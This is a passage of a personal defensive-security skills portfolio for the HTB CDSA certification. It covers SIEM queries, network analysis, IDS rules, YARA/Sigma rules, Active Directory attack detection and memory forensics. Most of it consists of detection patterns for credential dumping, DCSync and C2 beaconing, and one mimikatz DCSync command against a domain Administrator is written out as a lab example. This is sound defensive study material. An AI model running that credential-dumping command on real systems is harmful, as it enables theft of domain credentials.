# 🛡️ Technical Skills — HTB Certified Defensive Security Analyst (CDSA)

> The following technical skills were developed and documented during preparation for the **HTB CDSA** certification. Each section reflects hands-on, lab-validated knowledge extracted from my personal study notes. Skills are organised by industry domain and backed by the specific tool syntaxes, queries, and rule structures I know how to use.

---

## Table of Contents

1. [SIEM & Log Analysis](https://claude.ai/chat/df9bc183-2731-42cf-9c66-d87b4044c92a#1-siem--log-analysis)
2. [Network Traffic Analysis](https://claude.ai/chat/df9bc183-2731-42cf-9c66-d87b4044c92a#2-network-traffic-analysis)
3. [Intrusion Detection & Prevention (IDS/IPS)](https://claude.ai/chat/df9bc183-2731-42cf-9c66-d87b4044c92a#3-intrusion-detection--prevention-idsips)
4. [Detection Engineering](https://claude.ai/chat/df9bc183-2731-42cf-9c66-d87b4044c92a#4-detection-engineering)
5. [Active Directory Attack Detection](https://claude.ai/chat/df9bc183-2731-42cf-9c66-d87b4044c92a#5-active-directory-attack-detection)
6. [Digital Forensics & Incident Response (DFIR)](https://claude.ai/chat/df9bc183-2731-42cf-9c66-d87b4044c92a#6-digital-forensics--incident-response-dfir)
7. [Malware Analysis](https://claude.ai/chat/df9bc183-2731-42cf-9c66-d87b4044c92a#7-malware-analysis)
8. [Threat Hunting](https://claude.ai/chat/df9bc183-2731-42cf-9c66-d87b4044c92a#8-threat-hunting)

---

## 1. SIEM & Log Analysis

### Elastic Stack (ELK) / KQL

Proficient with the full Elastic Stack pipeline: **Beats → Logstash → Elasticsearch → Kibana**. Able to identify available data sources, explore fields, and build detection dashboards from scratch.

**KQL Query Syntax:**

- Free-text search across all fields:
    
    ```
    "svc-sql1"
    ```
    
- Filter by event code:
    
    ```
    event.code:4625
    ```
    
- Logical operators and compound filters:
    
    ```
    event.code:4625 AND winlog.event_data.SubStatus:0xC0000072
    ```
    
- Date-range filtering:
    
    ```
    event.code:4625 AND winlog.event_data.SubStatus:0xC0000072 AND @timestamp >= "2023-03-03T00:00:00.000Z" AND @timestamp <= "2023-03-06T23:59:59.999Z"
    ```
    
- Wildcard search:
    
    ```
    event.code:4625 AND user.name:admin*
    ```
    
- Exclude computer accounts from login dashboards:
    
    ```
    NOT user.name: *$ AND winlog.channel.keyword: Security
    ```
    

**Dashboard Use Cases Built:**

- Failed logins (all users / disabled accounts)
- Successful RDP logons by service accounts
- Users added/removed from local Administrator groups — using event codes `4732` / `4733`

---

### Splunk / SPL

Deep proficiency with SPL for threat detection, investigation, and alert creation.

**Data Discovery:**

```spl
| eventcount summarize=false index=* | table index
| metadata type=sourcetypes index=* | table sourcetype
| metadata type=sources index=* | table source
index=* sourcetype=* | bucket _time span=1d | stats count by _time, index, sourcetype | sort - _time
index=* sourcetype=* | rare limit=10 index, sourcetype
```

**Core SPL Constructs:**

```spl
-- Deduplication, sorting, field aliasing
index="main" sourcetype="WinEventLog:Sysmon" EventCode=1 | dedup Image | sort - _time | rename Image as Process

-- Statistical aggregation
index="main" sourcetype="WinEventLog:Sysmon" EventCode=3 | stats count by _time, Image

-- Eval for field creation
index="main" sourcetype="WinEventLog:Sysmon" EventCode=1 | eval Process_Path=lower(Image)

-- Rex for regex field extraction
index="main" EventCode=4662 | rex max_match=0 "[^%](?<guid>{.*})" | table guid

-- Transaction for session analysis
index="main" sourcetype="WinEventLog:Security" (EventCode=4624 OR EventCode=4634)
| transaction host startswith=eval(EventCode=4624) endswith=eval(EventCode=4634)
| eval SessionDuration_min = round(duration/60, 2)
| table host, SessionDuration_min

-- Subsearch to exclude top 100 most common processes
index="main" sourcetype="WinEventLog:Sysmon" EventCode=1 NOT [
  search index="main" sourcetype="WinEventLog:Sysmon" EventCode=1
  | top limit=100 Image | fields Image
] | table _time, Image, CommandLine, User, ComputerName

-- Time range (last 7 days)
index="main" earliest=-7d EventCode!=1
```

**Intrusion Detection SPL Searches:**

- Parent-child process anomaly hunting:
    
    ```spl
    index="main" sourcetype="WinEventLog:Sysmon" EventCode=1(Image="*cmd.exe" OR Image="*powershell.exe") ParentImage="C:\\Windows\\System32\\notepad.exe"
    ```
    
- LSASS access / credential dumping detection:
    
    ```spl
    index="main" EventCode=10 lsass | stats count by SourceImageindex="main" sourcetype="WinEventLog:Sysmon" EventCode=10 TargetImage="*lsass.exe" SourceUser!="*System"| stats count by SourceImage, TargetImage, GrantedAccess, SourceUser
    ```
    
- DCSync detection:
    
    ```spl
    index="main" EventCode=4662 Access_Mask=0x100 Account_Name!=*$
    ```
    
- Injected shellcode via unknown memory regions:
    
    ```spl
    index="main" CallTrace="*UNKNOWN*" SourceImage!="*Microsoft.NET*"CallTrace!=*ni.dll* CallTrace!=*clr.dll* CallTrace!=*wow64*SourceImage!="C:\\Windows\\Explorer.EXE"| where SourceImage!=TargetImage | stats count by SourceImage
    ```
    
- C# / CLR injection detection (Sysmon Event ID 7):
    
    ```spl
    index="main" EventCode=7 ImageLoaded="*clr.dll" | stats count by Image, SignatureStatus
    ```
    
- C2 callback identification (Sysmon Event ID 3):
    
    ```spl
    index="main" EventCode=3 Image="C:\\Windows\\System32\\rundll32.exe"| stats count by DestinationIp, DestinationPort
    ```
    

---

### Windows Event Log Analysis

Comprehensive knowledge of the Windows Security Event Log and their forensic significance:

|Event ID|Description|
|---|---|
|`4624`|Successful logon|
|`4625`|Failed logon|
|`4648`|Explicit credential logon (lateral movement indicator)|
|`4662`|AD object accessed (DCSync trigger)|
|`4672`|Special privileges assigned to new logon|
|`4698/4700/4701/4702`|Scheduled task created/enabled/disabled/updated|
|`4719`|Audit policy changed|
|`4732/4733`|Member added/removed from local group|
|`4738`|User account changed|
|`4768`|Kerberos TGT requested|
|`4769`|Kerberos service ticket (TGS) requested|
|`4771`|Kerberos pre-authentication failed|
|`4776`|DC attempted to validate credentials|
|`5140/5145`|Network share accessed|
|`7045`|New service installed|
|`1102`|Audit log cleared|

**XPath / XML Queries for Event Viewer:**

```xml
-- Filter by Event ID
*[System[(EventID=4625)]]

-- Multiple Event IDs
*[System[(EventID=4624 or EventID=4625 or EventID=4634)]]

-- Filter by username
*[EventData[Data[@Name='TargetUserName']='Administrator']]

-- DCSync property filter
*[EventData[Data[@Name='Properties']='1131f6aa-9c07-11d1-f79f-00c04fc2dcd2']]

-- Time (last 1 hour)
*[System[TimeCreated[timediff(@SystemTime) <= 3600000]]]

-- Exclude a process from results
*[System[(EventID=4688)]] and *[EventData[Data[@Name='NewProcessName']!='C:\Windows\System32\svchost.exe']]
```

---

### PowerShell — `Get-WinEvent` Mass Log Analysis

```powershell
# List all logs with record counts
Get-WinEvent -ListLog * | Select-Object LogName, RecordCount, IsClassicLog, IsEnabled, LogMode, LogType | Format-Table -AutoSize

# Load first 50 System events
Get-WinEvent -LogName 'System' -MaxEvents 50 | Select-Object TimeCreated, ID, ProviderName, LevelDisplayName, Message | Format-Table -AutoSize

# Load events from a .evtx file
Get-WinEvent -Path 'C:\Tools\chainsaw\EVTX-ATTACK-SAMPLES\...\exec_sysmon_1.evtx' -MaxEvents 5 | Select-Object TimeCreated, ID, ProviderName, LevelDisplayName, Message | Format-Table -AutoSize

# FilterHashtable — Sysmon Event ID 1 and 3
Get-WinEvent -FilterHashtable @{LogName='Microsoft-Windows-Sysmon/Operational'; ID=1,3} | Select-Object TimeCreated, ID, ProviderName, LevelDisplayName, Message | Format-Table -AutoSize

# FilterHashtable + date range
$startDate = (Get-Date -Year 2023 -Month 5 -Day 28).Date
$endDate   = (Get-Date -Year 2023 -Month 6 -Day 3).Date
Get-WinEvent -FilterHashtable @{LogName='Microsoft-Windows-Sysmon/Operational'; ID=1,3; StartTime=$startDate; EndTime=$endDate} | Select-Object TimeCreated, ID, ProviderName, LevelDisplayName, Message | Format-Table -AutoSize

# FilterHashtable + XML for network connection field extraction
Get-WinEvent -FilterHashtable @{LogName='Microsoft-Windows-Sysmon/Operational'; ID=3} | ForEach-Object {
  $xml = [xml]$_.ToXml()
  $eventData = $xml.Event.EventData.Data
  New-Object PSObject -Property @{
    SourceIP      = $eventData | Where-Object {$_.Name -eq "SourceIp"} | Select-Object -ExpandProperty '#text'
    DestinationIP = $eventData | Where-Object {$_.Name -eq "DestinationIp"} | Select-Object -ExpandProperty '#text'
    ProcessGuid   = $eventData | Where-Object {$_.Name -eq "ProcessGuid"} | Select-Object -ExpandProperty '#text'
  }
} | Where-Object {$_.DestinationIP -eq "52.113.194.132"}

# FilterXPath — detect Sysinternals EULA registry acceptance
Get-WinEvent -LogName 'Microsoft-Windows-Sysmon/Operational' -FilterXPath "*[EventData[Data[@Name='Image']='C:\Windows\System32\reg.exe']]"

# FilterXPath — network connection to suspicious IP
Get-WinEvent -LogName 'Microsoft-Windows-Sysmon/Operational' -FilterXPath "*[System[EventID=3] and EventData[Data[@Name='DestinationIp']='52.113.194.132']]"

# Property-based: detect encoded PowerShell via ParentCommandLine
Get-WinEvent -FilterHashtable @{LogName='Microsoft-Windows-Sysmon/Operational'; ID=1} | Where-Object {$_.Properties[21].Value -like "*-enc*"} | Format-List

# XML query for CLR/MSCOREE DLL loads (detect .NET injection)
$Query = @"
<QueryList>
  <Query Id="0">
    <Select Path="Microsoft-Windows-Sysmon/Operational">
      *[System[(EventID=7)]] and *[EventData[Data='mscoree.dll']] or *[EventData[Data='clr.dll']]
    </Select>
  </Query>
</QueryList>
"@
Get-WinEvent -FilterXml $Query | ForEach-Object {Write-Host $_.Message `n}
```

---

## 2. Network Traffic Analysis

### TCPDump

```bash
# Basic capture on interface
sudo tcpdump -i eth0

# Capture with hex + ASCII output
sudo tcpdump -i eth0 -X

# No DNS resolution, verbose, hex+ASCII, first 100 packets
sudo tcpdump -nvXc 100 -i eth0

# Read from a file, pipe-friendly
sudo tcpdump -Ar /tmp/capture.pcap -l | grep 'mailto:*'

# Write capture to file
sudo tcpdump -i eth0 -w capture.pcap

# Host filter (bidirectional)
sudo tcpdump -i eth0 host 172.16.146.2

# Source/destination filter
sudo tcpdump -i eth0 src host 172.16.146.2
sudo tcpdump -i eth0 dest net 172.16.146.0/24

# Port and protocol filters
sudo tcpdump -i eth0 tcp src port 80
sudo tcpdump -i eth0 tcp port 443
sudo tcpdump -i eth0 portrange 0-1024
sudo tcpdump -i eth0 udp
sudo tcpdump -i eth0 proto 17

# Packet size filters
sudo tcpdump -i eth0 less 64
sudo tcpdump -i eth0 greater 500

# Compound filters
sudo tcpdump -i eth0 host 192.168.0.1 and port 23
sudo tcpdump -r sus.pcap icmp or host 172.16.146.1
sudo tcpdump -r sus.pcap not icmp

# Filter out ICMP
sudo tcpdump -i eth0 not icmp
```

---

### Wireshark / TShark / Termshark

```bash
# TShark — capture with BPF filter
sudo tshark -i eth0 -f "host 172.16.146.2"

# TShark — list interfaces
tshark -D
```

**Wireshark Display Filters:**

|Filter|Purpose|
|---|---|
|`ip.addr == x.x.x.x`|Filter by host (bidirectional)|
|`ip.src == x.x.x.x` / `ip.dst == x.x.x.x`|Directional host filter|
|`tcp.port == 443`|TCP port filter|
|`tcp.port != 8080`|Exclude port|
|`ftp`|FTP control traffic|
|`ftp.request.command`|FTP commands only|
|`ftp-data`|FTP data transfer|
|`tcp.stream eq 5`|Follow specific TCP stream|
|`tcp.len == 312`|Match exact payload size (beacon detection)|

**Key Workflow — Decrypting RDP:**

1. Filter on `tcp.port == 3389`
2. Edit → Preferences → Protocols → TLS → RSA Keys
3. Add server IP (`10.129.x.x`), port `3389`, protocol `tpkt`, and the `server.key` file

---

### Zeek

```bash
# Analyse a PCAP offline
/usr/local/zeek/bin/zeek -C -r /home/htb-student/pcaps/psempire.pcap

# Extract DNS fields from dns.log (DNS exfiltration detection)
cat dns.log | /usr/local/zeek/bin/zeek-cut query | cut -d . -f1-7

# Top 10 data senders — TLS exfiltration detection
cat conn.log | /usr/local/zeek/bin/zeek-cut id.orig_h id.resp_h orig_bytes \
  | sort | grep -v -e '^$' | grep -v '-' \
  | datamash -g 1,2 sum 3 | sort -k 3 -rn | head -10

# Transfer a PCAP from target for local analysis
scp htb-student@[TARGET_IP]:/home/htb-student/pcaps/psempire.pcap .
```

**Key Zeek Log Files:**

|Log|Contents|
|---|---|
|`conn.log`|IP/TCP/UDP/ICMP connection records, data volumes, timing|
|`dns.log`|DNS queries and responses|
|`http.log`|HTTP requests, URIs, user agents, status codes|
|`smb_files.log`|SMB file transfer activity|
|`dce_rpc.log`|RPC calls — used to detect PsExec, PrintNightmare|
|`smb_mapping.log`|SMB share mappings|

**Beaconing Detection Indicators (via `conn.log`):**

- Repetitive connections to same destination IP
- Uniform `orig_bytes` / `resp_bytes` values
- Consistent connection timing intervals (~5 second periodicity)

---

## 3. Intrusion Detection & Prevention (IDS/IPS)

### Suricata

```bash
# Validate configuration
sudo suricata -T -c /etc/suricata/suricata.yaml

# Run against a PCAP file
suricata -r /home/htb-student/pcaps/suspicious.pcap

# Run with a specific rules file, suppress checksum errors
sudo suricata -r /home/htb-student/pcaps/psempire.pcap -l . -k none

# Live reload rules without restart
sudo kill -usr2 $(pidof suricata)

# Update rulesets
sudo suricata-update
sudo systemctl restart suricata

# Inspect extracted files from filestore
find /var/log/suricata/filestore -type f
xxd ./21/21742fc621f83041... | head

# Parse EVE JSON for specific event types
jq 'select(.event_type == "http")' /var/log/suricata/old_eve.json
```

**Suricata Rule Anatomy:**

```
action protocol src_ip src_port -> dst_ip dst_port (msg:"Description"; <options>; sid:X; rev:1;)
```

**Rule — PowerShell Empire C2 Detection:**

```suricata
alert http $HOME_NET any -> $EXTERNAL_NET any
(msg:"ET MALWARE Possible PowerShell Empire Activity Outbound";
flow:established,to_server;
content:"GET"; http_method;
content:"/"; http_uri; depth:1;
pcre:"/^(?:login\/process|admin\/get|news)\.php$/RU";
content:"session="; http_cookie;
pcre:"/^(?:[A-Z0-9+/]{4})*(?:[A-Z0-9+/]{2}==|[A-Z0-9+/]{3}=|[A-Z0-9+/]{4})$/CRi";
content:"Mozilla|2f|5.0|20 28|Windows|20|NT|20|6.1"; http_user_agent;
content:!"Referer"; content:!"Cache"; content:!"Accept";
sid:2027512; rev:1;)
```

**Rule — Covenant C2 Beaconing (Signature + Analytic):**

```suricata
-- Signature-based (hardcoded URL patterns)
alert tcp any any -> any any (msg:"detected by /en-us/test.html? url"; flow:to_server,established; content:"/en-us/test.html?"; metadata:service http; sid:3000012;)

-- Analytic-based (exact beacon payload size)
alert tcp $HOME_NET any -> any any (msg:"detected by size and counter"; dsize:312; detection_filter: track by_src, count 3, seconds 10; priority:1; sid:3000001;)
```

**Rule — Sliver C2 Detection (URI Pattern + Cookie):**

```suricata
alert tcp any any -> any any
(msg:"Sliver C2 Implant Detected";
content:"POST";
pcre:"/\/(php|api|upload|actions|rest|v1|oauth2callback|authenticate|oauth2|oauth|auth|database|db|namespaces)(.*?)((login|signin|api|samples|rpc|index|admin|register|sign-up)\.php)\?[a-z_]{1,2}=[a-z0-9]{1,10}/i";
sid:1000007; rev:1;)

alert tcp any any -> any any
(msg:"Sliver C2 Implant Detected - Cookie";
content:"Set-Cookie";
pcre:"/(PHPSESSID|SID|SSID|APISID|csrf-state|AWSALBCORS)\=[a-z0-9]{32}\;/";
sid:1000003; rev:1;)
```

**File Extraction in Suricata (`/etc/suricata/suricata.yaml`):**

```yaml
file-store:
  version: 2
  enabled: yes
  force-filestore: yes
```

```suricata
alert http any any -> any any (msg:"FILE store all"; filestore; sid:2; rev:1;)
```

---

### Snort 3

```bash
# Validate configuration
sudo snort -c /root/snorty/etc/snort/snort.lua --daq-dir /usr/local/lib/daq

# Read from PCAP
sudo snort -c /root/snorty/etc/snort/snort.lua --daq-dir /usr/local/lib/daq -r /home/htb-student/pcaps/icmp.pcap

# Listen on interface
sudo snort -c /root/snorty/etc/snort/snort.lua --daq-dir /usr/local/lib/daq -i ens160

# Run with local rules file, CMG alert output
sudo snort -c /root/snorty/etc/snort/snort.lua --daq-dir /usr/local/lib/daq -r /home/htb-student/pcaps/wannamine.pcap -R /home/htb-student/local.rules -A cmg

# List available modules
snort --help-modules

# Query module defaults
snort --help-config arp_spoof

# List available logger types
snort --list-plugins | grep logger
```

---

## 4. Detection Engineering

### YARA Rules

**Running YARA:**

```bash
# Scan a directory recursively
yara upx_packed.yar /home/htb-student/Samples/YARASigma/ -r 2>/dev/null

# Scan on Windows, suppress errors
yara64.exe -s C:\Rules\yara\dharma_ransomware.yar C:\Samples\YARASigma\ -r 2>null

# Scan all running processes (PowerShell)
Get-Process | ForEach-Object {
  "Scanning PID " + $_.id;
  & "yara64.exe" "C:\Rules\yara\meterpreter_shellcode.yar" $_.id
}

# Scan a specific PID
yara64.exe C:\Rules\yara\meterpreter_shellcode.yar 4568 --print-strings

# ETW-integrated scanning with SilkETW
.\SilkETW.exe -t user -pn Microsoft-Windows-PowerShell -ot file -p ./etw_ps_logs.json -l verbose -y C:\Rules\yara -yo Matches
.\SilkETW.exe -t user -pn Microsoft-Windows-DNS-Client -ot file -p ./etw_dns_logs.json -l verbose -y C:\Rules\yara -yo Matches
```

**YARA Rule Examples:**

```yara
-- UPX-packed malware detection
rule UPX_packed_executable {
    meta:
        description = "Detects UPX-packed executables"
    strings:
        $string_1 = "UPX0"
        $string_2 = "UPX1"
        $string_3 = "UPX2"
    condition:
        all of them
}

-- APT17 / ZoxPNG RAT (with PE module + imphash)
import "pe"
rule APT17_Malware_Oct17_Gen {
    meta:
        description = "Detects APT17 malware"
        author = "Florian Roth"
        date = "2017-10-03"
    strings:
        $x1 = "Mozilla/4.0 (compatible; MSIE 8.0; Windows NT 6.1; WOW64; Trident/4.0; SLCC2; .NETCLR 2.0.50727)" fullword ascii
        $s3 = "Cookie: SESSIONID=%s" fullword ascii
        $s5 = "Content-Type: image/x-png" fullword ascii
    condition:
        uint16(0) == 0x5a4d and filesize < 200KB and (
            pe.imphash() == "414bbd566b700ea021cfae3ad8f4d9b9" or
            1 of ($x*) or 6 of them
        )
}

-- Meterpreter reverse TCP shellcode (process memory scan)
rule meterpreter_reverse_tcp_shellcode {
    meta:
        description = "Rule for metasploit meterpreter reverse tcp raw shellcode"
    strings:
        $s1 = { fce8 8?00 0000 60 }
        $s2 = { 648b ??30 }
        $s3 = { 4c77 2607 }
        $s4 = "ws2_"
        $s5 = { 2980 6b00 }
        $s6 = { ea0f dfe0 }
        $s7 = { 99a5 7461 }
    condition:
        5 of them
}

-- Encrypted resource / Shamoon-style wiper detection
import "pe"
import "math"
rule susp_file_enumerator_with_encrypted_resource_101 {
    strings:
        $a1 = "FindFirstFile" ascii wide nocase
        $a2 = "FindNextFile" ascii wide nocase
        $a3 = "FindResource" ascii wide nocase
        $a4 = "LoadResource" ascii wide nocase
    condition:
        uint16(0) == 0x5A4D and all of them and filesize < 700000
        and pe.number_of_sections > 4 and pe.number_of_signatures == 0
        and for any i in (0..pe.number_of_resources - 1): (
            (math.entropy(pe.resources[i].offset, pe.resources[i].length) > 7.8)
            and pe.resources[i].id == 101
            and pe.resources[i].length > 20000
        )
}
```

**YARA Rule Authoring with yarGen:**

```bash
python3 yarGen.py -m /path/to/malware/dir -o output_rule.yar
```

---

### Sigma Rules

Sigma rules are written in YAML and converted to SIEM-specific queries using `pySigma`.

**Sigma Rule Example — LethalHTA Detection:**

```yaml
title: Potential LethalHTA Technique Execution
id: ed5d72a6-f8f4-479d-ba79-02f6a80d7471
status: test
description: Detects mshta.exe spawned by svchost.exe
logsource:
    category: process_creation
    product: windows
detection:
    selection:
        ParentImage|endswith: '\svchost.exe'
        Image|endswith: '\mshta.exe'
    condition: selection
falsepositives:
    - Unknown
level: high
```

**Key Sigma Concepts Mastered:**

- **Value modifiers**: `contains`, `startswith`, `endswith`, `re:`, `all`, `|lowercase|contains`
- **Detection logic**: Search identifiers with maps vs. string lists; condition operators (`and`, `or`, `not`, `all of them`, `1 of selection*`)
- **Log source attributes**: `category` (process_creation, network_connection), `product` (windows, linux), `service` (Security, sysmon)

---

### ETW (Event Tracing for Windows)

```cmd
-- List all running ETW sessions
logman query -ets

-- Query a specific session
logman query "EventLog-System" -ets

-- Find a specific provider
logman query providers | findstr "Winlogon"
logman query providers | findstr "Process"

-- Query full provider details
logman.exe query providers Microsoft-Windows-Winlogon
```

**SilkETW — ETW Data Collection:**

```cmd
-- Collect from Kernel-Process provider (detect parent PID spoofing)
SilkETW.exe -t user -pn Microsoft-Windows-Kernel-Process -ot file -p C:\windows\temp\etw.json

-- Collect .NET runtime events (detect execute-assembly / CLR injection)
SilkETW.exe -t user -pn Microsoft-Windows-DotNETRuntime -uk 0x2038 -ot file -p C:\windows\temp\etw.json
```

**Key ETW Providers for Detection:**

|Provider|Detects|
|---|---|
|`Microsoft-Windows-Kernel-Process`|Process injection, hollowing, parent PID spoofing|
|`Microsoft-Windows-Kernel-Network`|C2 connections, exfiltration|
|`Microsoft-Windows-DotNETRuntime`|Malicious .NET assembly loading (execute-assembly)|
|`Microsoft-Windows-PowerShell`|Obfuscated PS scripts, encoded payloads|
|`Microsoft-Windows-DNS-Client`|DNS tunneling, C2 domain beaconing|
|`Microsoft-Windows-Threat-Intelligence`|Requires PPL — deep kernel visibility|

---

### Sysmon

Key Sysmon Event IDs for detection engineering:

|Event ID|Description|Detection Use Case|
|---|---|---|
|`1`|Process creation|Parent-child anomalies, LOLBin abuse|
|`2`|File creation time change|Timestomping|
|`3`|Network connection|C2 beaconing, lateral movement|
|`7`|Image loaded (DLL)|DLL hijacking, CLR injection detection|
|`8`|CreateRemoteThread|Process injection|
|`10`|ProcessAccess|Credential dumping (LSASS access)|
|`11`|FileCreate|Payload drops, Zone.Identifier (downloads)|
|`13`|RegistryEvent (value set)|PsExec service registration, persistence|
|`17/18`|Pipe created/connected|PsExec named pipes, lateral movement|
|`22`|DNS query|C2 domain resolution, DNS beaconing|
|`25`|Process tampering|Process herpadering / hollowing|

**Sysmon Config:**

```cmd
sysmon.exe -c sysmonconfig-export.xml
```

---

## 5. Active Directory Attack Detection

### Detection — Reconnaissance

```spl
-- Native Windows binary recon detection (Splunk)
index="main" sourcetype="WinEventLog:Sysmon" EventCode=1
Image=*\\ipconfig.exe OR Image=*\\net.exe OR Image=*\\whoami.exe OR Image=*\\netstat.exe
OR Image=*\\nbtstat.exe OR Image=*\\hostname.exe OR Image=*\\tasklist.exe
| stats values(process) as process, min(_time) as _time by parent_process, parent_process_id, dest, user
| where mvcount(process) > 3

-- BloodHound/SharpHound LDAP recon detection (SilkETW + Splunk)
index=main source="WinEventLog:SilkService-Log"
| spath input=Message | rename XmlEventData.* as *
| table _time, ComputerName, ProcessName, ProcessId, DistinguishedName, SearchFilter
| search SearchFilter="*(samAccountType=805306368)*"
| stats count by ComputerName, ProcessName, ProcessId
| where count > 10
```

---

### Detection — Kerberoasting

```spl
-- Detect SPN enumeration via LDAP
index=main source="WinEventLog:SilkService-Log"
| spath input=Message | rename XmlEventData.* as *
| search SearchFilter="*(&(samAccountType=805306368)(servicePrincipalName=*)*"
| table _time, ComputerName, ProcessName, DistinguishedName, SearchFilter

-- Detect TGS requests without subsequent logon (Kerberoasting indicator)
index=main EventCode=4648 OR (EventCode=4769 AND service_name=iis_svc)
| dedup RecordNumber
| rex field=user "(?<username>[^@]+)"
| search username!=*$
| transaction username keepevicted=true maxspan=5s endswith=(EventCode=4648) startswith=(EventCode=4769)
| where closed_txn=0 AND EventCode=4769
| table _time, EventCode, service_name, username
```

**XPath filter for RC4 downgrade detection (Event ID 4769):**

```xml
*[EventData[Data[@Name='TicketEncryptionType']='0x17']]
```

---

### Detection — AS-REProasting

```spl
-- Detect accounts with pre-auth disabled queried via LDAP
index=main source="WinEventLog:SilkService-Log"
| spath input=Message | rename XmlEventData.* as *
| search SearchFilter="*(samAccountType=805306368)(userAccountControl:1.2.840.113556.1.4.803:=4194304)*"

-- Detect TGT requests with no pre-authentication (Event ID 4768)
index=main source="WinEventLog:Security" EventCode=4768 Pre_Authentication_Type=0
| rex field=src_ip "(\:\:ffff\:)?(?<src_ip>[0-9\.]+)"
| table _time, src_ip, user, Pre_Authentication_Type, Ticket_Encryption_Type
```

---

### Detection — PsExec

```spl
-- Sysmon Event ID 13: PsExec service registry write
index="main" sourcetype="WinEventLog:Sysmon" EventCode=13
Image="C:\\Windows\\system32\\services.exe"
TargetObject="HKLM\\System\\CurrentControlSet\\Services\\*\\ImagePath"
| rex field=Details "(?<reg_file_name>[^\\\]+)$"
| eval reg_file_name = lower(reg_file_name)
| stats values(Image) AS Image, values(Details) AS RegistryDetails, count by file_name, ComputerName

-- Sysmon Event ID 11: PsExec binary drop to ADMIN$
index="main" sourcetype="WinEventLog:Sysmon" EventCode=11 Image=System
| stats count by TargetFilename

-- Sysmon Event ID 18: Named pipe connection (PSEXESVC)
index="main" sourcetype="WinEventLog:Sysmon" EventCode=18 Image=System
| stats count by PipeName
```

---

### Detection — DCSync

```spl
-- Event ID 4662 with DCSync replication property GUIDs
index="main" EventCode=4662 Access_Mask=0x100 Account_Name!=*$
```

```xml
-- XPath filter for DCSync-specific properties
*[System[(EventID=4662)]]
and *[EventData[Data[@Name='Properties']='1131f6aa-9c07-11d1-f79f-00c04fc2dcd2'
  or Data[@Name='Properties']='1131f6ad-9c07-11d1-f79f-00c04fc2dcd2']]
```

**Attack Execution (for lab context):**

```cmd
mimikatz.exe
lsadump::dcsync /domain:eagle.local /user:Administrator
```

---

### Detection — Additional TTP-Based SPL Searches

```spl
-- Archive file creation (data exfiltration staging)
index="main" EventCode=11
(TargetFilename="*.zip" OR TargetFilename="*.rar" OR TargetFilename="*.7z")
| stats count by ComputerName, User, TargetFilename | sort - count

-- PowerShell downloading payloads
index="main" sourcetype="WinEventLog:Sysmon" EventCode=11 Image="*powershell.exe*"
| stats count by Image, TargetFilename | sort + count

-- Browser-downloaded files with Zone.Identifier (internet mark-of-the-web)
index="main" sourcetype="WinEventLog:Sysmon" EventCode=11 Image="*msedge.exe" TargetFilename="*Zone.Identifier"
| stats count by TargetFilename | sort + count

-- Execution from Downloads folder (suspicious)
index="main" EventCode=1 | regex Image="C:\\\\Users\\\\.*\\\\Downloads\\\\.*"
| stats count by Image

-- EXE/DLL created outside Windows directory (potential malware drop)
index="main" EventCode=11 (TargetFilename="*.exe" OR TargetFilename="*.dll") TargetFilename!="*\\windows\\*"
| stats count by User, TargetFilename | sort + count

-- Non-standard outbound port usage (C2 indicator)
index="main" EventCode=3
NOT (DestinationPort=80 OR DestinationPort=443 OR DestinationPort=22 OR DestinationPort=21)
| stats count by SourceIp, DestinationIp, DestinationPort | sort - count

-- Misspelled legitimate binary detection
index="main" sourcetype="WinEventLog:Sysmon" EventCode=1
(Image="*psexe*.exe" NOT (Image="*PSEXESVC.exe" OR Image="*PsExec64.exe"))
| table Image, CommandLine, ParentImage, ParentCommandLine

-- GitHub-hosted payload download detection (DNS, Sysmon ID 22)
index="main" sourcetype="WinEventLog:Sysmon" EventCode=22 QueryName="*github*"
| stats count by Image, QueryName
```

---

## 6. Digital Forensics & Incident Response (DFIR)

### Volatility Framework (Memory Forensics)

```bash
# Identify memory profile
vol.py -f /home/htb-student/MemoryDumps/Win7-2515534d.vmem imageinfo

# List running processes
vol.py -f /path/to/dump.vmem --profile=Win7SP1x64 pslist

# Rootkit-resistant process scan (pool tag scanning)
vol.py -f /path/to/dump.vmem --profile=Win7SP1x64 psscan

# Network connections and open ports
vol.py -f /path/to/dump.vmem --profile=Win7SP1x64 netscan

# Detect injected code (PAGE_EXECUTE_READWRITE regions)
vol.py -f /path/to/dump.vmem --profile=Win7SP1x64 malfind --pid=608

# List open handles (by type)
vol.py -f /path/to/dump.vmem --profile=Win7SP1x64 handles -p 1512 --object-type=Key
vol.py -f /path/to/dump.vmem --profile=Win7SP1x64 handles -p 1512 --object-type=File
vol.py -f /path/to/dump.vmem --profile=Win7SP1x64 handles -p 1512 --object-type=Process

# List Windows services
vol.py -f /path/to/dump.vmem --profile=Win7SP1x64 svcscan | more

# List loaded DLLs for a process
vol.py -f /path/to/dump.vmem --profile=Win7SP1x64 dlllist -p 1512

# List registry hives
vol.py -f /path/to/dump.vmem --profile=Win7SP1x64 hivelist

# Process command-line arguments
vol.py -f /path/to/dump.vmem --profile=Win7SP1x64 cmdline

# Find DLL loaded by a specific process
vol.py -f /path/to/dump.vmem --profile=Win7SP1x64 dlllist | grep zlib1
```

**Rootkit Detection — DKOM (Direct Kernel Object Manipulation):**

- `pslist` relies on the `EPROCESS` doubly-linked list — can be unlinked by rootkits
- `psscan` bypasses this by scanning raw memory for `EPROCESS` pool tags — rootkit-resistant

---

### Memory String Analysis

```bash
# Extract IPv4 addresses from memory dump
strings /path/to/dump.vmem | grep -E "\b([0-9]{1,3}\.){3}[0-9]{1,3}\b"

# Extract email addresses
strings /path/to/dump.vmem | grep -oE "\b[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[A-Za-z]{2,4}\b"

# Find cmd/PowerShell artifacts
strings /path/to/dump.vmem | grep -E "(cmd|powershell|bash)[^\s]+"

# Windows — search memory files for URLs
.\strings64.exe "C:\Users\*\Desktop\*" | Select-String -Pattern "https?:\/\/(?:www\.)?[^\s/$.?#].[^\s]*" -AllMatches > web.txt
```

---

### Static Malware Analysis

**Linux:**

```bash
# Identify file type via magic bytes
file /path/to/malware.exe
hexdump -C /path/to/malware.exe | more

# File hashing
md5sum /path/to/malware.exe
sha256sum /path/to/malware.exe

# String extraction
strings -n 15 /path/to/malware.exe
floss /path/to/malware.exe

# UPX unpacking
upx -d -o unpacked_malware.exe packed_malware.exe

# IMPHASH calculation (Python)
python3 imphash_calc.py /path/to/malware.exe

# Fuzzy hashing (SSDEEP)
ssdeep /path/to/malware.exe
ssdeep -pb /path/to/samples/

# PE section entropy (Python — detects encrypted/compressed resources)
python3 section_entropy.py /path/to/malware.exe

# .NET decompilation
